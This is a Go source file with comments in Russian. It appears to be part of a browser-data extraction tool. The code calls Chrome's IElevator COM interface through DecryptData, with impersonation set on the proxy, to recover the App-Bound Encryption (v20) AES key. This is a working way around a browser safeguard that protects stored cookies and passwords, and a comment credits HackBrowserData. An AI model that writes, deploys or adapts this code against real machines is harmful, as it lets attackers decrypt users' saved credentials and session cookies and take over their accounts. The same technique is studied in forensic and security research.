//go:build windows

package main

import (
	"encoding/hex"
	"errors"
	"fmt"
	"runtime"
	"strings"
	"syscall"
	"unsafe"

	"golang.org/x/sys/windows"
)

// guid — Windows GUID в памяти (mixed-endian Data1..3).
type guid struct {
	Data1 uint32
	Data2 uint16
	Data3 uint16
	Data4 [8]byte
}

// parseGUID разбирает строку "{XXXXXXXX-XXXX-XXXX-XXXX-XXXXXXXXXXXX}".
func parseGUID(s string) (guid, error) {
	var g guid
	clean := strings.Trim(strings.TrimSpace(s), "{}")
	parts := strings.Split(clean, "-")
	if len(parts) != 5 {
		return g, fmt.Errorf("некорректный GUID: %q", s)
	}
	if len(parts[0]) != 8 || len(parts[1]) != 4 || len(parts[2]) != 4 || len(parts[3]) != 4 || len(parts[4]) != 12 {
		return g, fmt.Errorf("некорректная длина GUID: %q", s)
	}
	d1, err := hex.DecodeString(parts[0])
	if err != nil {
		return g, err
	}
	g.Data1 = uint32(d1[0])<<24 | uint32(d1[1])<<16 | uint32(d1[2])<<8 | uint32(d1[3])
	d2, err := hex.DecodeString(parts[1])
	if err != nil {
		return g, err
	}
	g.Data2 = uint16(d2[0])<<8 | uint16(d2[1])
	d3, err := hex.DecodeString(parts[2])
	if err != nil {
		return g, err
	}
	g.Data3 = uint16(d3[0])<<8 | uint16(d3[1])
	rest, err := hex.DecodeString(parts[3] + parts[4])
	if err != nil || len(rest) != 8 {
		return g, fmt.Errorf("некорректный Data4 в GUID: %q", s)
	}
	copy(g.Data4[:], rest)
	return g, nil
}

var (
	modOle32    = windows.NewLazySystemDLL("ole32.dll")
	modOleaut32 = windows.NewLazySystemDLL("oleaut32.dll")
	modKernel32 = windows.NewLazySystemDLL("kernel32.dll")

	procCoInitializeEx    = modOle32.NewProc("CoInitializeEx")
	procCoUninitialize    = modOle32.NewProc("CoUninitialize")
	procCoCreateInstance  = modOle32.NewProc("CoCreateInstance")
	procCoSetProxyBlanket = modOle32.NewProc("CoSetProxyBlanket")
	procSysAllocString    = modOleaut32.NewProc("SysAllocStringByteLen")
	procSysStringByteLen  = modOleaut32.NewProc("SysStringByteLen")
	procSysFreeString     = modOleaut32.NewProc("SysFreeString")
	procRtlMoveMemory     = modKernel32.NewProc("RtlMoveMemory")
	procRtlZeroMemory     = modKernel32.NewProc("RtlZeroMemory")
)

const (
	coinitApartmentThreaded = 0x2
	clsctxLocalServer       = 0x4
	rpcCAuthnDefault        = 0xFFFFFFFF
	rpcCAuthzDefault        = 0xFFFFFFFF
	rpcCAuthnLevelPktPriv   = 6
	rpcCImpLevelImpersonate = 3
	eoacDynamicCloaking     = 0x40
)

func hresultFailed(hr uintptr) bool {
	return int32(uint32(hr)) < 0
}

// decryptAppBoundKeyWindows вызывает IElevator::DecryptData через COM (без внедрения в процесс
// браузера) и возвращает 32-байтный AES-ключ v20. Если Chrome отклоняет валидацию пути
// вызывающего процесса, возвращается HRESULT-ошибка (статус skipped_app_bound).
func decryptAppBoundKeyWindows(payload []byte, cfg abeConfig) ([]byte, error) {
	if len(payload) == 0 {
		return nil, errors.New("пустой App-Bound blob")
	}
	clsid, err := parseGUID(cfg.CLSID)
	if err != nil {
		return nil, err
	}
	hr, _, _ := procCoInitializeEx.Call(0, coinitApartmentThreaded)
	needUninit := false
	switch uint32(hr) {
	case 0, 1: // S_OK / S_FALSE
		needUninit = true
	case 0x80010106: // RPC_E_CHANGED_MODE — уже инициализировано в другом apartment
	default:
		if hresultFailed(hr) {
			return nil, fmt.Errorf("CoInitializeEx: HRESULT 0x%08X", uint32(hr))
		}
	}
	if needUninit {
		defer procCoUninitialize.Call()
	}

	var ppv unsafe.Pointer
	var lastErr uint32
	created := false
	for _, iidStr := range cfg.IIDs {
		iid, perr := parseGUID(iidStr)
		if perr != nil {
			continue
		}
		hr, _, _ = procCoCreateInstance.Call(
			uintptr(unsafe.Pointer(&clsid)),
			0,
			clsctxLocalServer,
			uintptr(unsafe.Pointer(&iid)),
			uintptr(unsafe.Pointer(&ppv)),
		)
		if hresultFailed(hr) || ppv == nil {
			ppv = nil
			lastErr = uint32(hr)
			continue
		}
		created = true
		break
	}
	if !created {
		return nil, fmt.Errorf("CoCreateInstance(IElevator): HRESULT 0x%08X", lastErr)
	}
	defer func() {
		// IUnknown::Release (vtable slot 2).
		if ppv != nil {
			vtbl := *(*unsafe.Pointer)(ppv)
			if vtbl != nil {
				release := *(*uintptr)(unsafe.Add(vtbl, 2*unsafe.Sizeof(uintptr(0))))
				if release != 0 {
					_, _, _ = syscall.SyscallN(release, uintptr(ppv))
				}
			}
		}
	}()

	// Разрешаем олицетворение клиента (как в HackBrowserData / xaitax).
	_, _, _ = procCoSetProxyBlanket.Call(
		uintptr(ppv),
		uintptr(rpcCAuthnDefault),
		uintptr(rpcCAuthzDefault),
		0,
		rpcCAuthnLevelPktPriv,
		rpcCImpLevelImpersonate,
		0,
		eoacDynamicCloaking,
	)

	// BSTR с зашифрованным ключом.
	bstrIn, _, _ := procSysAllocString.Call(
		uintptr(unsafe.Pointer(&payload[0])),
		uintptr(uint32(len(payload))),
	)
	runtime.KeepAlive(payload)
	if bstrIn == 0 {
		return nil, errors.New("SysAllocStringByteLen вернул NULL")
	}
	defer procSysFreeString.Call(bstrIn)

	// DecryptData(obj, BSTR ciphertext, BSTR* plaintext, DWORD* last_error) — слот vtable.
	vtbl := *(*unsafe.Pointer)(ppv)
	if vtbl == nil {
		return nil, errors.New("пустая vtable IElevator")
	}
	fn := *(*uintptr)(unsafe.Add(vtbl, uintptr(cfg.Slot)*unsafe.Sizeof(uintptr(0))))
	if fn == 0 {
		return nil, fmt.Errorf("пустой слот DecryptData (%d)", cfg.Slot)
	}
	var outBSTR uintptr
	var decryptErr uint32
	hr, _, _ = syscall.SyscallN(
		fn,
		uintptr(ppv),
		bstrIn,
		uintptr(unsafe.Pointer(&outBSTR)),
		uintptr(unsafe.Pointer(&decryptErr)),
	)
	if hresultFailed(hr) {
		return nil, fmt.Errorf("IElevator::DecryptData: HRESULT 0x%08X (last_error=%d)", uint32(hr), decryptErr)
	}
	if outBSTR == 0 {
		return nil, errors.New("IElevator::DecryptData вернул пустой BSTR")
	}
	defer procSysFreeString.Call(outBSTR)
	byteLen, _, _ := procSysStringByteLen.Call(outBSTR)
	if byteLen != 32 {
		return nil, fmt.Errorf("IElevator::DecryptData вернул ключ длиной %d байт (ожидалось 32)", byteLen)
	}
	key := make([]byte, byteLen)
	_, _, _ = procRtlMoveMemory.Call(uintptr(unsafe.Pointer(&key[0])), outBSTR, byteLen)
	// Затираем BSTR до освобождения.
	_, _, _ = procRtlZeroMemory.Call(outBSTR, byteLen)
	return key, nil
}

// decryptAppBoundKey — Windows-реализация: выбирает конфигурацию браузера и вызывает COM.
func decryptAppBoundKey(payload []byte, browserName string) ([]byte, error) {
	cfg, ok := abeConfigForBrowser(browserName)
	if !ok {
		return nil, fmt.Errorf("App-Bound Encryption не настроена для %s", browserName)
	}
	return decryptAppBoundKeyWindows(payload, cfg)
}
